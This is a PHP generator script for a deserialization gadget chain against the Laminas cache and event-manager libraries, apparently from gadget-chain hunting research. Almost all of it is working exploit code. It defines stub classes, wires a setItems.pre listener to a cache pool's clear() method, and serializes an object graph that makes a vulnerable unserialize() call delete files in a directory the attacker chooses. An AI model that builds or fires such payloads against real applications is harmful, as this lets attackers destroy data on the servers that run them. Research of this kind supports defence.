<?php
/**
 * PHP deserialization-chain payload generator
 * project: laminas  chain: fd-pool-clear
 * chain: setItems.pre` listener `[pool2,'clear']` -> PSR-6 `clear()` with namespace `ns` -> `Filesystem::clearByNamespace → unlink` (Filesystem.php:310) → exh/tests/fd-pool-clear.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-pool-clear.php > payload.ser
 */

namespace Laminas\Cache\Psr\CacheItemPool {
#[\AllowDynamicProperties]
class CacheItemPoolDecorator {
    public $deferred;
    public $clock;
    public $storage;
    public $maximumKeyLength;
}

#[\AllowDynamicProperties]
class CacheItem {
    public $expiration;
    public $clock;
    public $key;
    public $value;
    public $isHit;
}
}

namespace Laminas\Cache\Psr {
#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace Laminas\Cache\Storage\Adapter {
#[\AllowDynamicProperties]
class Filesystem {
    public $events;
    public $eventHandles;
    public $pluginRegistry;
    public $capabilities;
    public $options;
    public $totalSpace;
    public $lastFileSpecId;
    public $lastFileSpec;
    public $filesystem;
    public $clock;
}

#[\AllowDynamicProperties]
class FilesystemOptions {
    public $__strictMode__;
    public $__prioritizedProperties__;
    public $adapter;
    public $keyPattern;
    public $namespace;
    public $readable;
    public $ttl;
    public $writable;
    public $cacheDir;
    public $clearStatCache;
    public $dirLevel;
    public $dirPermission;
    public $fileLocking;
    public $filePermission;
    public $namespaceSeparator;
    public $noAtime;
    public $noCtime;
    public $umask;
    public $unserializableClasses;
}
}

namespace Laminas\EventManager {
#[\AllowDynamicProperties]
class EventManager {
    public $events;
    public $eventPrototype;
    public $identifiers;
    public $sharedManager;
}

#[\AllowDynamicProperties]
class Event {
    public $name;
    public $target;
    public $params;
    public $stopPropagation;
}
}

namespace Laminas\Cache\Storage {
#[\AllowDynamicProperties]
class Capabilities {
    public $maxKeyLength;
    public $ttlSupported;
    public $namespaceIsPrefix;
    public $supportedDataTypes;
    public $ttlPrecision;
    public $usesRequestTime;
}
}

namespace Laminas\Cache\Storage\Adapter\Filesystem {
#[\AllowDynamicProperties]
class LocalFilesystemInteraction {
}

#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/laminas/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00maximumKeyLength"];
$v3 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit"];
setp($v3, "expiration", null);
$v5 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v6 = new \DateTimeZone("UTC");
setp($v5, "timeZone", $v6);
setp($v3, "clock", $v5);
setp($v3, "key", "fd-pool-clear-outer");
setp($v3, "value", "x");
setp($v3, "isHit", true);
setp($v1, "deferred", ["k" => $v3]);
$v12 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v13 = new \DateTimeZone("UTC");
setp($v12, "timeZone", $v13);
setp($v1, "clock", $v12);
$v16 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00options", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00totalSpace", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpecId", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpec", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00filesystem", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00clock"];
$v17 = (new \ReflectionClass('Laminas\\EventManager\\EventManager'))->newInstanceWithoutConstructor();
$v17->__props = ["\x00*\x00events", "\x00*\x00eventPrototype", "\x00*\x00identifiers", "\x00*\x00sharedManager"];
$v23 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00maximumKeyLength"];
setp($v23, "deferred", []);
$v25 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v26 = new \DateTimeZone("UTC");
setp($v25, "timeZone", $v26);
setp($v23, "clock", $v25);
$v29 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v29->__props = ["\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00options", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00totalSpace", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpecId", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpec", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00filesystem", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00clock"];
$v30 = (new \ReflectionClass('Laminas\\EventManager\\EventManager'))->newInstanceWithoutConstructor();
$v30->__props = ["\x00*\x00events", "\x00*\x00eventPrototype", "\x00*\x00identifiers", "\x00*\x00sharedManager"];
setp($v30, "events", []);
$v32 = (new \ReflectionClass('Laminas\\EventManager\\Event'))->newInstanceWithoutConstructor();
$v32->__props = ["\x00*\x00name", "\x00*\x00target", "\x00*\x00params", "\x00*\x00stopPropagation"];
setp($v32, "name", null);
setp($v32, "target", null);
setp($v32, "params", []);
setp($v32, "stopPropagation", false);
setp($v30, "eventPrototype", $v32);
setp($v30, "identifiers", [0 => "Laminas\\Cache\\Storage\\Adapter\\AbstractAdapter", 1 => "Laminas\\Cache\\Storage\\Adapter\\Filesystem"]);
setp($v30, "sharedManager", null);
setp($v29, "events", $v30);
setp($v29, "eventHandles", []);
setp($v29, "pluginRegistry", null);
$v43 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Capabilities'))->newInstanceWithoutConstructor();
$v43->__props = ["maxKeyLength", "ttlSupported", "namespaceIsPrefix", "supportedDataTypes", "ttlPrecision", "usesRequestTime"];
setp($v43, "maxKeyLength", 247);
setp($v43, "ttlSupported", true);
setp($v43, "namespaceIsPrefix", true);
setp($v43, "supportedDataTypes", ["NULL" => true, "boolean" => true, "integer" => true, "double" => true, "string" => true, "array" => true, "object" => "object", "resource" => false]);
setp($v43, "ttlPrecision", 1);
setp($v43, "usesRequestTime", false);
setp($v29, "capabilities", $v43);
$v58 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v58->__props = ["\x00*\x00__strictMode__", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00keyPattern", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00unserializableClasses"];
setp($v58, "__strictMode__", true);
setp($v58, "__prioritizedProperties__", []);
setp($v58, "adapter", $v29);
setp($v58, "keyPattern", "");
setp($v58, "namespace", "ns");
setp($v58, "readable", true);
setp($v58, "ttl", 0);
setp($v58, "writable", true);
setp($v58, "cacheDir", "/data/phpggc-hunt/projects/laminas/exh/proof/fd-pool-clear-dir");
setp($v58, "clearStatCache", false);
setp($v58, "dirLevel", 0);
setp($v58, "dirPermission", false);
setp($v58, "fileLocking", true);
setp($v58, "filePermission", false);
setp($v58, "namespaceSeparator", "");
setp($v58, "noAtime", true);
setp($v58, "noCtime", true);
setp($v58, "umask", false);
setp($v58, "unserializableClasses", true);
setp($v29, "options", $v58);
setp($v29, "totalSpace", null);
setp($v29, "lastFileSpecId", "");
setp($v29, "lastFileSpec", "");
$v81 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\LocalFilesystemInteraction'))->newInstanceWithoutConstructor();
$v81->__props = [];
setp($v29, "filesystem", $v81);
$v82 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock'))->newInstanceWithoutConstructor();
$v82->__props = ["\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock\x00timeZone"];
$v83 = new \DateTimeZone("UTC");
setp($v82, "timeZone", $v83);
setp($v29, "clock", $v82);
setp($v23, "storage", $v29);
setp($v23, "maximumKeyLength", 247);
setp($v17, "events", ["setItems.pre" => [1 => [0 => [0 => [0 => $v23, 1 => "clear"]]]]]);
$v88 = (new \ReflectionClass('Laminas\\EventManager\\Event'))->newInstanceWithoutConstructor();
$v88->__props = ["\x00*\x00name", "\x00*\x00target", "\x00*\x00params", "\x00*\x00stopPropagation"];
setp($v88, "name", null);
setp($v88, "target", null);
setp($v88, "params", []);
setp($v88, "stopPropagation", false);
setp($v17, "eventPrototype", $v88);
setp($v17, "identifiers", [0 => "Laminas\\Cache\\Storage\\Adapter\\AbstractAdapter", 1 => "Laminas\\Cache\\Storage\\Adapter\\Filesystem"]);
setp($v17, "sharedManager", null);
setp($v16, "events", $v17);
setp($v16, "eventHandles", []);
setp($v16, "pluginRegistry", null);
$v99 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Capabilities'))->newInstanceWithoutConstructor();
$v99->__props = ["maxKeyLength", "ttlSupported", "namespaceIsPrefix", "supportedDataTypes", "ttlPrecision", "usesRequestTime"];
setp($v99, "maxKeyLength", 249);
setp($v99, "ttlSupported", true);
setp($v99, "namespaceIsPrefix", true);
setp($v99, "supportedDataTypes", ["NULL" => true, "boolean" => true, "integer" => true, "double" => true, "string" => true, "array" => true, "object" => "object", "resource" => false]);
setp($v99, "ttlPrecision", 1);
setp($v99, "usesRequestTime", false);
setp($v16, "capabilities", $v99);
$v114 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v114->__props = ["\x00*\x00__strictMode__", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00keyPattern", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00unserializableClasses"];
setp($v114, "__strictMode__", true);
setp($v114, "__prioritizedProperties__", []);
setp($v114, "adapter", $v16);
setp($v114, "keyPattern", "");
setp($v114, "namespace", "");
setp($v114, "readable", true);
setp($v114, "ttl", 0);
setp($v114, "writable", true);
setp($v114, "cacheDir", "/data/phpggc-hunt/projects/laminas/exh/proof");
setp($v114, "clearStatCache", false);
setp($v114, "dirLevel", 0);
setp($v114, "dirPermission", false);
setp($v114, "fileLocking", true);
setp($v114, "filePermission", false);
setp($v114, "namespaceSeparator", "");
setp($v114, "noAtime", true);
setp($v114, "noCtime", true);
setp($v114, "umask", false);
setp($v114, "unserializableClasses", true);
setp($v16, "options", $v114);
setp($v16, "totalSpace", null);
setp($v16, "lastFileSpecId", "");
setp($v16, "lastFileSpec", "");
$v137 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\LocalFilesystemInteraction'))->newInstanceWithoutConstructor();
$v137->__props = [];
setp($v16, "filesystem", $v137);
$v138 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock'))->newInstanceWithoutConstructor();
$v138->__props = ["\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock\x00timeZone"];
$v139 = new \DateTimeZone("UTC");
setp($v138, "timeZone", $v139);
setp($v16, "clock", $v138);
setp($v1, "storage", $v16);
setp($v1, "maximumKeyLength", 249);

echo hunt_ws($v1);
}
